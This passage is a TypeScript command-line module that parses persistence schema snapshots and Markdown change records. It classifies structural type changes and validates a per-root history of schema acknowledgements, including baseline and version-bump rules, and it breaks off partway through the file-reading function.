/** Verify and acknowledge persistence type changes from current-tree schema history. */

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { existsSync, mkdirSync, readFileSync, readdirSync, writeFileSync } from 'node:fs'
import { basename, join, resolve } from 'node:path'
import { parseArgs } from 'node:util'
import { JSON_SCHEMA, load } from 'js-yaml'
import {
  SCHEMA_NODE_KEY_LENGTH, canonicalizeSchema, encodePersistenceSnapshot, renderPersistenceSnapshot,
  schemaChildren, schemaDigest, schemaTableEntry, serializeSchemaNode,
} from './persistence-schema-model.ts'
import { matchingSourceCompatibility, sourceKindGroups, validSourceCompatibility } from './persistence-source-policy.ts'
import type {
  CanonicalSchema, PersistenceRoot, PersistenceSchemaInventory, PersistenceType,
  SchemaNode, SchemaProperty, SchemaTupleElement, SourceCompatibility,
} from './persistence-schema-model.ts'
import { extractPersistenceSchema } from './persistence-schema.ts'
import { persistenceCatalogArtifacts } from './gen-persistence-catalog.ts'
import { renderPersistencePair } from './persistence-artifacts.ts'
import { loadPersistenceFinalization } from './persistence-finalization.ts'
import type { PersistenceArtifact } from './persistence-artifacts.ts'

const HISTORY_DIRECTORY = 'docs/persistence-changes'
const CURRENT_SCHEMA = 'docs/persistence-schema.json'
const ID_PATTERN = /^\d{4}-\d{2}-\d{2}-[a-z0-9]+(?:-[a-z0-9]+)*$/u
const DIGEST_PATTERN = /^[a-f0-9]{64}$/u
const EXPLANATION_PLACEHOLDER = 'TODO: explain this change.'
const EVIDENCE_PLACEHOLDER = 'TODO: record validation evidence.'

/** The author's acknowledgement of one mechanically classified transition. */
export type PersistenceDecision = 'same-version' | 'version-bump'

/** One root's successor; null after values preserve a deletion in its history. */
export interface PersistenceChange {
  readonly root: string
  readonly previous: string | null
  readonly after: string | null
  readonly decision: PersistenceDecision
}

/** A document's machine record, independent of its translated prose. */
export interface PersistenceChangeRecord {
  readonly schemaVersion: 1
  readonly id: string
  readonly baseline: boolean
  readonly changes: readonly PersistenceChange[]
}

/** A parsed acknowledgement and its self-contained after schemas. */
export interface PersistenceHistoryEntry {
  readonly record: PersistenceChangeRecord
  readonly snapshot: PersistenceSchemaInventory
}

/** One detected type change, with a path that reviewers can locate. */
export interface PersistenceTypeChange {
  readonly kind: PersistenceTypeChangeKind
  readonly path: string
  readonly description: string
  readonly requiresCompatibilityReview: boolean
}

const CHANGE_DESCRIPTIONS = {
  'root-added': 'root added',
  'root-removed': 'root removed',
  'root-classification-changed': 'root classification changed',
  'type-changed': 'type changed',
  'property-removed': 'property removed',
  'property-made-optional': 'property made optional',
  'property-made-required': 'property made required',
  'optional-property-added': 'optional property added',
  'required-property-added': 'required property added',
  'index-signature-changed': 'index signature changed',
  'tuple-length-changed': 'tuple length changed',
  'tuple-element-cardinality-changed': 'tuple element cardinality changed',
  'payload-version-added': 'event payload version added',
  'union-variants-changed': 'union variants changed',
  'source-policy-changed': 'source compatibility policy changed',
  'attribution-kind-added': 'attribution-only source kind added',
} as const

/** Stable structural classification independent of diagnostic prose. */
export type PersistenceTypeChangeKind = keyof typeof CHANGE_DESCRIPTIONS

/** Author-supplied paragraphs used to complete one language of a change record. */
export interface PersistenceChangeProse {
  readonly summary: string
  readonly compatibility: string
  readonly verification: string
}

/** Explicit bilingual prose; the CLI supplies no compatibility or validation claims. */
export interface PersistenceChangeProsePair {
  readonly en: PersistenceChangeProse
  readonly zh: PersistenceChangeProse
}

interface ReportedChange extends PersistenceTypeChange {
  readonly root: string
}

interface RootTransition {
  readonly root: string
  readonly kind: PersistenceRoot['kind']
  readonly before: string | null
  readonly after: string | null
}

class PersistenceChangeFailure extends Error {
  constructor(
    message: string, readonly code: string, readonly changes: readonly ReportedChange[] = [],
    readonly roots: readonly RootTransition[] = [],
  ) {
    super(message)
  }
}

interface CommandResult {
  readonly schemaVersion: 1
  readonly ok: boolean
  readonly operation: 'check' | 'baseline' | 'record' | 'update'
  readonly message: string
  readonly changes: readonly ReportedChange[]
  readonly roots: readonly RootTransition[]
  readonly files: readonly string[]
  readonly recordId?: string
  readonly code?: string
}

interface Tip {
  readonly id: string
  readonly root: PersistenceRoot | null
}

/** Verified per-root history tips; historical schemas need not match the current tree. */
export interface PersistenceHistory {
  readonly entries: readonly PersistenceHistoryEntry[]
  readonly tips: ReadonlyMap<string, Tip>
}

function record(value: unknown, label: string): Record<string, unknown> {
  if (value === null || typeof value !== 'object' || Array.isArray(value)) throw new Error(`${label} must be an object`)
  return value as Record<string, unknown>
}

function keys(value: Record<string, unknown>, expected: readonly string[], label: string, optional: readonly string[] = []): void {
  const missing = expected.find(key => !Object.hasOwn(value, key))
  const unexpected = Object.keys(value).find(key => !expected.includes(key) && !optional.includes(key))
  if (missing !== undefined || unexpected !== undefined) throw new Error(`${label}: ${missing === undefined ? `unknown field ${unexpected}` : `missing field ${missing}`}`)
}

function array(value: unknown, label: string): unknown[] {
  if (!Array.isArray(value)) throw new Error(`${label} must be an array`)
  return value
}

function textValue(value: unknown, label: string): string {
  if (typeof value !== 'string' || value.length === 0) throw new Error(`${label} must be a non-empty string`)
  return value
}

function bool(value: unknown, label: string): boolean {
  if (typeof value !== 'boolean') throw new Error(`${label} must be boolean`)
  return value
}

function identifier(value: unknown, label: string): string {
  const id = textValue(value, label)
  if (!ID_PATTERN.test(id)) throw new Error(`${label} must be YYYY-MM-DD-slug`)
  return id
}

function digest(value: unknown, label: string): string {
  const result = textValue(value, label)
  if (!DIGEST_PATTERN.test(result)) throw new Error(`${label} must be a SHA-256 digest`)
  return result
}

function parseNode(value: unknown, label: string, formatVersion: 1 | 2, ref: (value: unknown) => number): SchemaNode {
  const node = record(value, label)
  switch (node.kind) {
    case 'primitive':
      keys(node, ['kind', 'type'], label)
      if (!['null', 'boolean', 'number', 'string', 'never'].includes(String(node.type))) throw new Error(`${label}: invalid primitive`)
      return { kind: 'primitive', type: node.type as Extract<SchemaNode, { kind: 'primitive' }>['type'] }
    case 'literal':
      keys(node, ['kind', 'value'], label)
      if (!['string', 'boolean', 'number'].includes(typeof node.value)
        || typeof node.value === 'number' && !Number.isFinite(node.value)) throw new Error(`${label}: invalid literal`)
      return { kind: 'literal', value: node.value as string | number | boolean }
    case 'opaque':
      keys(node, ['kind', 'reason'], label)
      if (!['any', 'unknown'].includes(String(node.reason))) throw new Error(`${label}: invalid opaque reason`)
      return { kind: 'opaque', reason: node.reason as 'any' | 'unknown' }
    case 'array':
      keys(node, ['kind', 'element'], label)
      return { kind: 'array', element: ref(node.element) }
    case 'tuple':
      keys(node, ['kind', 'elements'], label)
      return { kind: 'tuple', elements: array(node.elements, label).map((rawElement): SchemaTupleElement => {
        const element = record(rawElement, label)
        keys(element, ['type', 'optional', 'rest'], label)
        return { type: ref(element.type), optional: bool(element.optional, label), rest: bool(element.rest, label) }
      }) }
    case 'object': {
      keys(node, ['kind', 'properties', 'indices'], label)
      const names = new Set<string>()
      const properties = array(node.properties, label).map((rawProperty): SchemaProperty => {
        const property = record(rawProperty, label)
        keys(property, ['name', 'type', 'optional'], label, formatVersion === 2 ? ['compatibility'] : [])
        if (typeof property.name !== 'string') throw new Error(`${label}: property name must be a string`)
        const name = property.name
        if (names.has(name)) throw new Error(`${label}: duplicate property ${name}`)
        names.add(name)
        return { name, type: ref(property.type), optional: bool(property.optional, label),
          ...(property.compatibility === undefined ? {} : { compatibility: parseCompatibility(property.compatibility, label) }) }
      })
      const indices = array(node.indices, label).map((rawIndex) => {
        const entry = record(rawIndex, label)
        keys(entry, ['key', 'value'], label)
        return { key: ref(entry.key), value: ref(entry.value) }
      })
      return { kind: 'object', properties, indices }
    }
    case 'union':
      keys(node, ['kind', 'types'], label)
      if (array(node.types, label).length === 0) throw new Error(`${label}: empty union`)
      return { kind: 'union', types: (node.types as unknown[]).map(ref) }
    default:
      throw new Error(`${label}: unknown schema node kind ${String(node.kind)}`)
  }
}

function parseCompatibility(value: unknown, label: string): SourceCompatibility {
  const policy = record(value, `${label} source compatibility`)
  keys(policy, ['version', 'policy', 'binding', 'discriminator', 'unknownKinds', 'attributionKinds'], label)
  if (policy.version !== 1 || policy.policy !== 'session-source-attribution'
    || (policy.binding !== 'session.user-message.source' && policy.binding !== 'session.developer-message.source')
    || policy.discriminator !== 'kind' || policy.unknownKinds !== 'preserve') {
    throw new Error(`${label}: unsupported source compatibility policy`)
  }
  return { version: 1, policy: 'session-source-attribution', binding: policy.binding, discriminator: 'kind', unknownKinds: 'preserve',
    attributionKinds: array(policy.attributionKinds, label).map(kind => textValue(kind, label)) }
}

/** Parse the committed current inventory or an enforced acknowledgement snapshot.
 * @param text - JSON text in the layout written by encodePersistenceSnapshot.
 * @returns the validated inventory with canonical graphs.
 */
export function parsePersistenceSnapshot(text: string): PersistenceSchemaInventory {
  return parseSnapshot(text, false)
}

/** Parse a historical inventory with path-only source references and optional surface operations.
 * @param text - JSON text captured from a historical source tree.
 * @returns the validated inventory; current acknowledgements use the strict parser.
 */
export function parseHistoricalPersistenceSnapshot(text: string): PersistenceSchemaInventory {
  return parseSnapshot(text, true)
}

function parseSnapshot(text: string, historical: boolean): PersistenceSchemaInventory {
  const parsed: unknown = JSON.parse(text)
  const input = record(parsed, 'schema inventory')
  keys(input, ['formatVersion', 'roots', 'types', 'nodes'], 'schema inventory')
  const formatVersion = input.formatVersion
  if (formatVersion !== 1 && formatVersion !== 2) throw new Error('unsupported persistence schema normalization version')
  const table = record(input.nodes, 'schema nodes')
  const nodeKeys = Object.keys(table)
  const positions = new Map(nodeKeys.map((key, index) => [key, index]))
  const position = (value: unknown, label: string): number => {
    const found = typeof value === 'string' ? positions.get(value) : undefined
    if (found === undefined) throw new Error(`${label} references an unknown schema node`)
    return found
  }
  const graph = nodeKeys.map(key =>
    parseNode(table[key], `schema node ${key}`, formatVersion, value => position(value, `schema node ${key}`)))
  for (const [index, key] of nodeKeys.entries()) {
    const node = graph[index] as SchemaNode
    if (node.kind === 'object') {
      for (const property of node.properties) {
        if (property.compatibility !== undefined && !validSourceCompatibility(graph, node, property)) {
          throw new Error(`schema node ${key}: invalid source compatibility binding or attribution kinds`)
        }
      }
    }
    const [canonicalKey, canonical] = schemaTableEntry(graph, index)
    if (canonicalKey !== key) throw new Error(`schema node ${key}: key does not match its subgraph digest`)
    if (JSON.stringify(canonical) !== JSON.stringify(table[key])) throw new Error(`schema node ${key}: node is not canonical`)
  }
  const used = new Set<number>()
  const graphOf = (graphDigest: string, label: string): CanonicalSchema => {
    const prefix = graphDigest.slice(0, SCHEMA_NODE_KEY_LENGTH)
    const index = positions.get(prefix)
    if (index === undefined) throw new Error(`${label}: no schema node for digest prefix ${prefix}`)
    const pending = [index]
    while (pending.length > 0) {
      const next = pending.pop() as number
      if (used.has(next)) continue
      used.add(next)
      pending.push(...schemaChildren(graph[next] as SchemaNode))
    }
    const schema = canonicalizeSchema(graph, index)
    if (graphDigest !== schemaDigest(schema)) throw new Error(`${label}: schema digest mismatch`)
    return schema
  }
  const names = new Set<string>()
  const roots = array(input.roots, 'schema roots').map((rawRoot): PersistenceRoot => {
    const root = record(rawRoot, 'schema root')
    keys(root, ['key', 'kind', 'digest'], 'schema root', ['event', 'surface'])
    const key = textValue(root.key, 'root key')
    if (names.has(key)) throw new Error(`duplicate schema root ${key}`)
    names.add(key)
    if (root.kind === 'event') {
      if (key !== `event:${textValue(root.event, 'event name')}`) throw new Error(`invalid event root key ${key}`)
      bool(root.surface, 'event surface membership')
    } else if ((root.kind !== 'header' || !['SessionHeader', 'JsonlHeaderLine'].includes(key))
      && (root.kind !== 'envelope' || key !== 'SessionEventEnvelope')) throw new Error(`invalid schema root ${key}`)
    if (root.kind !== 'event' && (root.event !== undefined || root.surface !== undefined)) throw new Error(`${key}: non-event metadata`)
    const schema = graphOf(digest(root.digest, `${key} digest`), key)
    if (root.kind === 'event') validateEventMetadata(schema, String(root.event), root.surface === true, historical)
    return root.kind === 'event'
      ? { key, kind: 'event', event: root.event as string, surface: root.surface as boolean, digest: root.digest as string, schema }
      : { key, kind: root.kind, digest: root.digest as string, schema }
  })
  const types = array(input.types, 'schema types').map((rawType): PersistenceType => {
    const type = record(rawType, 'schema type')
    keys(type, ['digest', 'names', 'sources'], 'schema type')
    const typeDigest = digest(type.digest, 'shared digest')
    const schema = graphOf(typeDigest, `shared schema ${typeDigest}`)
    const typeNames = array(type.names, 'type names').map(name => textValue(name, 'type name'))
    const sources = array(type.sources, 'type sources').map((source) => {
      const location = textValue(source, 'type source')
      if (historical && /:\d+(?::\d+)?$|#L\d+(?:-L\d+)?$/u.test(location)) {
        throw new Error('historical schema sources must omit line numbers')
      }
      return location
    })
    return { digest: typeDigest, schema, names: typeNames, sources }
  })
  const orphan = nodeKeys.find((_, index) => !used.has(index))
  if (orphan !== undefined) throw new Error(`schema node ${orphan} is not reachable from any root or type`)
  const inventory: PersistenceSchemaInventory = { formatVersion, roots, types }
  const serialized = new Map(nodeKeys.map((key, index) =>
    [key, serializeSchemaNode(graph[index] as SchemaNode, child => nodeKeys[child] as string)]))
  if (renderPersistenceSnapshot(inventory, serialized) !== text) throw new Error('schema inventory is not in canonical layout')
  return inventory
}

function validateEventMetadata(schema: CanonicalSchema, event: string, surface: boolean, historical: boolean): void {
  const pending = [0]
  const visited = new Set<number>()
  while (pending.length > 0) {
    const index = pending.pop() as number
    if (visited.has(index)) continue
    visited.add(index)
    const node = schema.nodes[index] as SchemaNode
    if (node.kind === 'union') { pending.push(...node.types); continue }
    if (node.kind !== 'object') throw new Error(`${event}: event schema must be an object`)
    const tag = node.properties.find(property => property.name === 'type')
    const value = tag === undefined ? undefined : schema.nodes[tag.type]
    if (tag?.optional !== false || value?.kind !== 'literal' || value.value !== event) throw new Error(`${event}: event schema type does not match its root`)
    const operation = node.properties.find(property => property.name === 'surfaceOp')
    if (surface ? operation === undefined || !historical && operation.optional : operation !== undefined) throw new Error(`${event}: surface metadata does not match its schema`)
  }
}

function subDigest(schema: CanonicalSchema, node: number): string {
  return schemaDigest(canonicalizeSchema(schema.nodes, node))
}

function matchUnionVariants(candidates: readonly (readonly number[])[]): number[] | undefined {
  const owners = new Map<number, number>()
  function assign(previous: number, visited: Set<number>): boolean {
    for (const next of candidates[previous] ?? []) {
      if (visited.has(next)) continue
      visited.add(next)
      const owner = owners.get(next)
      if (owner === undefined || assign(owner, visited)) {
        owners.set(next, previous)
        return true
      }
    }
    return false
  }
  for (let previous = 0; previous < candidates.length; previous += 1) {
    if (!assign(previous, new Set())) return undefined
  }
  const matches: number[] = []
  for (const [next, previous] of owners) matches[previous] = next
  return matches
}

/** Classify structural differences using the reader promises saved with each schema.
 * @param before - predecessor root, or absence for an addition.
 * @param after - successor root, or absence for deletion.
 * @returns concrete changes and their compatibility-review requirement.
 */
export function classifyPersistenceChange(before: PersistenceRoot | null, after: PersistenceRoot | null): PersistenceTypeChange[] {
  if (before === null) {
    return after === null ? [] : [{ path: after.key, kind: 'root-added', description: 'root added',
      requiresCompatibilityReview: after.kind !== 'event' || after.surface !== false }]
  }
  if (after === null) return [{ path: before.key, kind: 'root-removed', description: 'root removed', requiresCompatibilityReview: true }]
  const key = after.key
  const oldRoot = before
  const newRoot = after
  const describe = (path: string, kind: PersistenceTypeChangeKind, requiresCompatibilityReview = true): PersistenceTypeChange =>
    ({ path, kind, description: CHANGE_DESCRIPTIONS[kind], requiresCompatibilityReview })
  const changes: PersistenceTypeChange[] = []
  if (before.kind !== after.kind || before.surface !== after.surface) changes.push(describe(key, 'root-classification-changed'))
  if (before.digest === after.digest) return changes
  const fingerprints = [new Map<number, string>(), new Map<number, string>()] as const
  const fingerprint = (schema: CanonicalSchema, index: number, side: 0 | 1): string => {
    let result = fingerprints[side].get(index)
    if (result === undefined) { result = subDigest(schema, index); fingerprints[side].set(index, result) }
    return result
  }
  type Scope = 'event' | 'body' | 'strict'
  function compare(
    oldIndex: number, newIndex: number, path: string, scope: Scope, ancestors: ReadonlySet<string>,
  ): PersistenceTypeChange[] {
    if (fingerprint(oldRoot.schema, oldIndex, 0) === fingerprint(newRoot.schema, newIndex, 1)) return []
    const pair = `${oldIndex}:${newIndex}:${scope}`
    if (ancestors.has(pair)) return []
    // Recursive pairs are assumptions for this candidate only. A failed sibling
    // or unmatched union arm cannot leave a cached success for another candidate.
    const active = new Set(ancestors).add(pair)
    const differences: PersistenceTypeChange[] = []
    const add = (path: string, kind: PersistenceTypeChangeKind, requiresCompatibilityReview = true): void => {
      differences.push(describe(path, kind, requiresCompatibilityReview))
    }
    const descend = (oldType: number, newType: number, child: string, childScope: Scope): void => {
      differences.push(...compare(oldType, newType, child, childScope, active))
    }
    const oldNode = oldRoot.schema.nodes[oldIndex] as SchemaNode
    const newNode = newRoot.schema.nodes[newIndex] as SchemaNode
    if (oldRoot.kind === 'event' && oldRoot.surface === false && scope === 'body' && path === `${key}.data`) {
      const oldTypes = oldNode.kind === 'union' ? oldNode.types : [oldIndex]
      const newTypes = newNode.kind === 'union' ? newNode.types : [newIndex]
      const payloadVersion = (schema: CanonicalSchema, index: number): number | undefined => {
        const node = schema.nodes[index]
        if (node?.kind !== 'object') return undefined
        const property = node.properties.find(property => property.name === 'version' && !property.optional)
        const version = schema.nodes[property?.type ?? -1]
        return version?.kind === 'literal' && typeof version.value === 'number'
          && Number.isSafeInteger(version.value) && version.value >= 0 ? version.value : undefined
      }
      const versions = oldTypes.map(index => payloadVersion(oldRoot.schema, index))
      const oldHashes = new Set(oldTypes.map(index => fingerprint(oldRoot.schema, index, 0)))
      const newHashes = new Set(newTypes.map(index => fingerprint(newRoot.schema, index, 1)))
      const added = newTypes.filter(index => !oldHashes.has(fingerprint(newRoot.schema, index, 1)))
      if (versions.every(version => version !== undefined) && added.length > 0
        && [...oldHashes].every(hash => newHashes.has(hash))
        && added.every(index => (payloadVersion(newRoot.schema, index) ?? -1) > Math.max(...versions))) {
        return [describe(path, 'payload-version-added', false)]
      }
    }
    if (oldNode.kind !== newNode.kind) return [describe(path, 'type-changed')]
    if (oldNode.kind === 'object' && newNode.kind === 'object') {
      const oldProps = new Map(oldNode.properties.map(property => [property.name, property]))
      const newProps = new Map(newNode.properties.map(property => [property.name, property]))
      for (const [name, property] of oldProps) {
        const next = newProps.get(name)
        const child = `${path}.${name}`
        if (next === undefined) { add(child, 'property-removed'); continue }
        if (property.optional !== next.optional) add(child, next.optional ? 'property-made-optional' : 'property-made-required', scope !== 'body' || !next.optional)
        const childScope = scope === 'body' || scope === 'event' && name === 'data' ? 'body' : 'strict'
        if (property.compatibility !== undefined || next.compatibility !== undefined) {
          const oldGroups = sourceKindGroups(oldRoot.schema.nodes, property.type)
          const newGroups = sourceKindGroups(newRoot.schema.nodes, next.type)
          if (childScope === 'body' && property.compatibility !== undefined && next.compatibility !== undefined
            && oldGroups !== undefined && newGroups !== undefined
            && validSourceCompatibility(oldRoot.schema.nodes, oldNode, property)
            && validSourceCompatibility(newRoot.schema.nodes, newNode, next)
            && matchingSourceCompatibility(property.compatibility, next.compatibility, oldGroups.keys())) {
            for (const [kind, oldTypes] of oldGroups) {
              const newTypes = newGroups.get(kind)
              if (newTypes === undefined) add(`${child}[kind=${JSON.stringify(kind)}]`, 'union-variants-changed')
              else differences.push(...compareAlternatives(oldTypes, newTypes, `${child}[kind=${JSON.stringify(kind)}]`, childScope, active))
            }
            for (const kind of newGroups.keys()) {
              if (!oldGroups.has(kind)) add(`${child}[kind=${JSON.stringify(kind)}]`,
                next.compatibility.attributionKinds.includes(kind) ? 'attribution-kind-added' : 'union-variants-changed',
                !next.compatibility.attributionKinds.includes(kind))
            }
            continue
          }
          if (JSON.stringify(property.compatibility) !== JSON.stringify(next.compatibility)) add(child, 'source-policy-changed')
        }
        descend(property.type, next.type, child, childScope)
      }
      for (const [name, property] of newProps) {
        if (!oldProps.has(name)) add(`${path}.${name}`, property.optional ? 'optional-property-added' : 'required-property-added', scope !== 'body' || !property.optional)
      }
      const oldIndices = new Map(oldNode.indices.map(entry => [fingerprint(oldRoot.schema, entry.key, 0), entry]))
      const newIndices = new Map(newNode.indices.map(entry => [fingerprint(newRoot.schema, entry.key, 1), entry]))
      if (oldIndices.size !== newIndices.size || [...oldIndices.keys()].some(index => !newIndices.has(index))) add(path, 'index-signature-changed')
      for (const [index, entry] of oldIndices) {
        const next = newIndices.get(index)
        if (next !== undefined) descend(entry.value, next.value, `${path}[*]`, scope === 'body' ? 'body' : 'strict')
      }
      return differences
    }
    if (oldNode.kind === 'array' && newNode.kind === 'array') {
      return compare(oldNode.element, newNode.element, `${path}[]`, scope === 'body' ? 'body' : 'strict', active)
    }
    if (oldNode.kind === 'tuple' && newNode.kind === 'tuple') {
      if (oldNode.elements.length !== newNode.elements.length) return [describe(path, 'tuple-length-changed')]
      for (const [index, element] of oldNode.elements.entries()) {
        const next = newNode.elements[index] as SchemaTupleElement
        if (element.optional !== next.optional || element.rest !== next.rest) add(`${path}[${index}]`, 'tuple-element-cardinality-changed')
        descend(element.type, next.type, `${path}[${index}]`, scope === 'body' ? 'body' : 'strict')
      }
      return differences
    }
    if (oldNode.kind === 'union' && newNode.kind === 'union') {
      return compareAlternatives(oldNode.types, newNode.types, path, scope, active)
    }
    return [describe(path, 'type-changed')]
  }
  function compareAlternatives(
    oldTypes: readonly number[], newTypes: readonly number[], path: string, scope: Scope, active: ReadonlySet<string>,
  ): PersistenceTypeChange[] {
    if (oldTypes.length !== newTypes.length) return [describe(path, 'union-variants-changed')]
    const candidates = oldTypes.map(oldType => newTypes.map(newType => compare(oldType, newType, path, scope, active)))
    const matching = matchUnionVariants(candidates.map(row => row.flatMap((candidate, index) =>
      candidate.every(change => !change.requiresCompatibilityReview) ? [index] : [])))
    if (matching !== undefined) return matching.flatMap((next, previous) => candidates[previous]?.[next] ?? [])
    const oldByHash = new Map(oldTypes.map(index => [fingerprint(oldRoot.schema, index, 0), index]))
    const newByHash = new Map(newTypes.map(index => [fingerprint(newRoot.schema, index, 1), index]))
    const removed = [...oldByHash].filter(([hash]) => !newByHash.has(hash)).map(([, index]) => index)
    const added = [...newByHash].filter(([hash]) => !oldByHash.has(hash)).map(([, index]) => index)
    if (removed.length === 1 && added.length === 1) return compare(removed[0] as number, added[0] as number, path, scope, active)
    return [describe(path, 'union-variants-changed')]
  }
  changes.push(...compare(0, 0, key, before.kind === 'event' ? 'event' : 'strict', new Set()))
  if (changes.length === 0) changes.push(describe(key, 'type-changed'))
  return [...new Map(changes.map(change =>
    [JSON.stringify([change.path, change.kind, change.requiresCompatibilityReview]), change])).values()]
}

function parseDocument(source: string, filename: string, allowIncomplete = false): PersistenceChangeRecord {
  const frontmatter = /^---\n([\s\S]*?)\n---\n/u.exec(source)
  if (frontmatter === null || record(load(frontmatter[1] as string, { schema: JSON_SCHEMA }), filename).kind !== 'persistence-change') throw new Error(`${filename}: kind must be persistence-change`)
  const openings = [...source.matchAll(/^```yaml persistence-change\s*$/gmu)]
  const block = /^```yaml persistence-change[^\S\n]*\n([\s\S]*?)^```[^\S\n]*$/mu.exec(source)
  if (openings.length !== 1 || block === null) throw new Error(`${filename}: expected exactly one persistence-change block`)
  const input = record(load(block[1] as string, { schema: JSON_SCHEMA }), filename)
  keys(input, ['schemaVersion', 'id', 'baseline', 'changes'], filename)
  if (input.schemaVersion !== 1) throw new Error(`${filename}: unsupported acknowledgement schema version`)
  const id = identifier(input.id, filename)
  if (basename(filename) !== `${id}.md`) throw new Error(`${filename}: record id does not match filename`)
  bool(input.baseline, filename)
  const roots = new Set<string>()
  for (const value of array(input.changes, `${filename} changes`)) {
    const change = record(value, filename)
    keys(change, ['root', 'previous', 'after', 'decision'], filename)
    const root = textValue(change.root, 'changed root')
    if (roots.has(root)) throw new Error(`${filename}: duplicate change for ${root}`)
    roots.add(root)
    if (change.previous !== null) identifier(change.previous, 'previous record')
    if (change.after !== null) digest(change.after, 'after digest')
    if (change.decision !== 'same-version' && change.decision !== 'version-bump') throw new Error(`${filename}: invalid compatibility decision`)
  }
  if (roots.size === 0) throw new Error(`${filename}: changes must not be empty`)
  if (!allowIncomplete && (source.includes(EXPLANATION_PLACEHOLDER) || source.includes(EVIDENCE_PLACEHOLDER))) throw new Error(`${filename}: complete compatibility and verification prose`)
  return input as unknown as PersistenceChangeRecord
}

function headerVersion(root: PersistenceRoot | null): number | undefined {
  if (root === null) return undefined
  const node = root.schema.nodes[0]
  if (node?.kind !== 'object') return undefined
  const property = node.properties.find(item => item.name === 'version')
  if (property === undefined) return undefined
  const version = root.schema.nodes[property.type]
  return version?.kind === 'literal' && typeof version.value === 'number' && Number.isSafeInteger(version.value) ? version.value : undefined
}

/** Check every historical transition and return each root's unique current tip.
 * @param entries - parsed documents and their self-contained schema snapshots.
 * @returns validated history and tips, without consulting Git or current source.
 */
export function validatePersistenceHistory(entries: readonly PersistenceHistoryEntry[]): PersistenceHistory {
  if (entries.filter(entry => entry.record.baseline).length !== 1) throw new Error('persistence history requires exactly one baseline')
  const records = new Map<string, PersistenceHistoryEntry>()
  for (const entry of entries) {
    if (records.has(entry.record.id)) throw new Error(`duplicate persistence record ${entry.record.id}`)
    records.set(entry.record.id, entry)
    const expected = entry.record.changes.filter(change => change.after !== null).map(change => change.root).sort()
    if (JSON.stringify(expected) !== JSON.stringify(entry.snapshot.roots.map(root => root.key).sort())) throw new Error(`${entry.record.id}: snapshot roots do not match acknowledged after schemas`)
    for (const change of entry.record.changes) {
      const root = entry.snapshot.roots.find(root => root.key === change.root)
      if ((root?.digest ?? null) !== change.after) throw new Error(`${entry.record.id}: after digest mismatch for ${change.root}`)
      if (entry.record.baseline && (change.previous !== null || change.after === null || change.decision !== 'same-version')) throw new Error(`${entry.record.id}: invalid baseline transition`)
    }
  }
  const states = new Map<string, 'visiting' | 'visited'>()
  const successors = new Map<string, string>()
  const nodes = new Map<string, { entry: PersistenceHistoryEntry; change: PersistenceChange }>()
  const tips = new Map<string, Tip>()
  const nodeKey = (id: string | null, root: string): string => JSON.stringify([id, root])
  for (const entry of entries) for (const change of entry.record.changes) {
    const parentKey = nodeKey(change.previous, change.root)
    if (successors.has(parentKey)) throw new Error(`forked persistence history for ${change.root}: ${successors.get(parentKey)} and ${entry.record.id}`)
    successors.set(parentKey, entry.record.id)
    nodes.set(nodeKey(entry.record.id, change.root), { entry, change })
  }
  function visit(id: string, root: string): PersistenceRoot | null {
    const key = nodeKey(id, root)
    const found = nodes.get(key)
    if (found === undefined) throw new Error(`missing predecessor ${id} for ${root}`)
    if (states.get(key) === 'visiting') throw new Error(`cycle in persistence history for ${root}`)
    const after = found.entry.snapshot.roots.find(item => item.key === root) ?? null
    if (states.get(key) === 'visited') return after
    states.set(key, 'visiting')
    const before = found.change.previous === null ? null : visit(found.change.previous, root)
    if (!found.entry.record.baseline) {
      const differences = classifyPersistenceChange(before, after)
      if (differences.length === 0) throw new Error(`${id}: unchanged acknowledgement for ${root}`)
      if (root === 'SessionHeader' && headerVersion(before) !== headerVersion(after) && found.change.decision !== 'version-bump') {
        throw new PersistenceChangeFailure(`${id}: SessionHeader.version changes require an increasing version-bump transition`,
          'version-transition-required', differences.map(change => ({ root, ...change })), [rootTransition(before, after)])
      }
      if (found.change.decision === 'version-bump') {
        const header = found.entry.record.changes.find(change => change.root === 'SessionHeader')
        const oldHeader = header?.previous === null || header === undefined ? null : visit(header.previous, 'SessionHeader')
        const from = headerVersion(oldHeader)
        const to = headerVersion(found.entry.snapshot.roots.find(item => item.key === 'SessionHeader') ?? null)
        if (from === undefined || to === undefined || to <= from) {
          throw new PersistenceChangeFailure(`${id}: version-bump requires this record's own increasing SessionHeader.version transition`,
            'version-transition-required', differences.map(change => ({ root, ...change })), [rootTransition(before, after)])
        }
      }
    }
    states.set(key, 'visited')
    if (!successors.has(key)) tips.set(root, { id, root: after })
    return after
  }
  for (const entry of entries) for (const change of entry.record.changes) visit(entry.record.id, change.root)
  const baseline = entries.find(entry => entry.record.baseline) as PersistenceHistoryEntry
  if (!baseline.snapshot.roots.some(root => root.key === 'SessionHeader')
    || !baseline.snapshot.roots.some(root => root.key === 'SessionEventEnvelope')
    || !baseline.snapshot.roots.some(root => root.key === 'JsonlHeaderLine')) {
    throw new Error('baseline requires SessionHeader, JsonlHeaderLine, and SessionEventEnvelope roots')
  }
  return { entries, tips }
}

/** Read and validate all current-tree persistence acknowledgement files.
 * @param root - checkout or isolated fixture root.
 * @returns checked history without comparing its tips to current source.
 */
export function loadPersistenceHistory(root: string): PersistenceHistory {
  return validatePersistenceHistory(readPersistenceEntries(root))
}

function readPersistenceEntries(root: string, allowIncompleteId?: string): PersistenceHistoryEntry[] {
  const directory = join(root, HISTORY_DIRECTORY)
  if (!existsSync(directory)) throw new Error('persistence history is missing; use pnpm run persistence-changes --baseline ID for explicit initialization')
  const files = readdirSync(directory).sort()
  const documents = files.filter(file => file.endsWith('.md') && !file.endsWith('.zh.md') && file !== 'README.md' && file !== 'AGENTS.md')
  const snapshots = new Set(files.filter(file => file.endsWith('.schema.json')))
  const entries = documents.map((filename) => {
    const source = readFileSync(join(directory, filename), 'utf8').replaceAll('\r\n', '\n')
    const allowIncomplete = filename === `${allowIncompleteId}.md`
    const change = parseDocument(source, filename, allowIncomplete)
    const snapshotName = `${change.id}.schema.json`
    if (!snapshots.delete(snapshotName)) throw new Error(`${filename}: missing schema snapshot ${snapshotName}`)
    const snapshot = parsePersistenceSnapshot(readFileSync(join(directory, snapshotName), 'utf8').replaceAll('\r\n', '\n'))
    const translatedName = `${change.id}.zh.md`
    if (!files.includes(translatedName)) throw new Error(`${filename}: missing Chinese counterpart`)
    const translated = readFileSync(join(directory, translatedName), 'utf8').replaceAll('\r\n', '\n')
    const englishBlock = source.match(/^```yaml persistence-change[^\S\n]*\n([\s\S]*?)^```[^\S\n]*$/mu)?.[1]
